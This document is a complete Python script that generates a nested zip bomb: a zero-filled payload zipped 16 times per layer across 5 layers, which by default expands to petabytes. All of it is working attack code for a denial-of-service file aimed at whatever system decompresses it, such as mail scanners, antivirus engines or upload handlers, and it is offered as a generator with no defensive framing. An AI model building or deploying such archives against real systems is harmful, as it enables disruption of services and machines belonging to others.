#!/usr/bin/env python3
"""Generate a nested zip bomb: payload * fanout**depth bytes when fully extracted."""

import argparse
import io
import os
import shutil
import zipfile


def build_layer(fanout, source_path, out_path):
    """Zip `fanout` copies of one file into a new archive."""
    with open(source_path, "rb") as f:
        blobs = [f.seek(0) or f.read() for _ in range(fanout)]
    with zipfile.ZipFile(out_path, "w", zipfile.ZIP_DEFLATED, allowZip64=True) as zf:
        for i, blob in enumerate(blobs):
            zf.writestr(f"bomb {i}.zip", blob)


def main():
    ap = argparse.ArgumentParser(description="Generate a nested zip bomb.")
    ap.add_argument("--payload-mib", type=int, default=4096, help="size of bottom payload in MiB (default 4096)")
    ap.add_argument("--fanout", type=int, default=16, help="copies per level (default 16)")
    ap.add_argument("--depth", type=int, default=5, help="nesting depth (default 5)")
    ap.add_argument("-o", "--output", default="bomb.zip", help="output file")
    args = ap.parse_args()

    tmp = os.path.join(os.path.dirname(os.path.abspath(args.output)), ".bombbuild")
    os.makedirs(tmp, exist_ok=True)

    payload = os.path.join(tmp, "payload.bin")
    with open(payload, "wb") as f:
        chunk = b"\x00" * (1024 * 1024)
        for _ in range(args.payload_mib):
            f.write(chunk)

    cur = payload
    for level in range(1, args.depth + 1):
        nxt = os.path.join(tmp, f"level{level}.zip")
        build_layer(args.fanout, cur, nxt)
        cur = nxt
        print(f"level {level}/{args.depth}: archive now {os.path.getsize(cur):,} bytes")

    shutil.move(cur, args.output)
    shutil.rmtree(tmp, ignore_errors=True)
    print(f"\nwritten: {args.output} ({os.path.getsize(args.output):,} bytes)")
    print(f"fully extracted total: {args.payload_mib * 1024**2 * args.fanout**args.depth:,} bytes")


if __name__ == "__main__":
    main()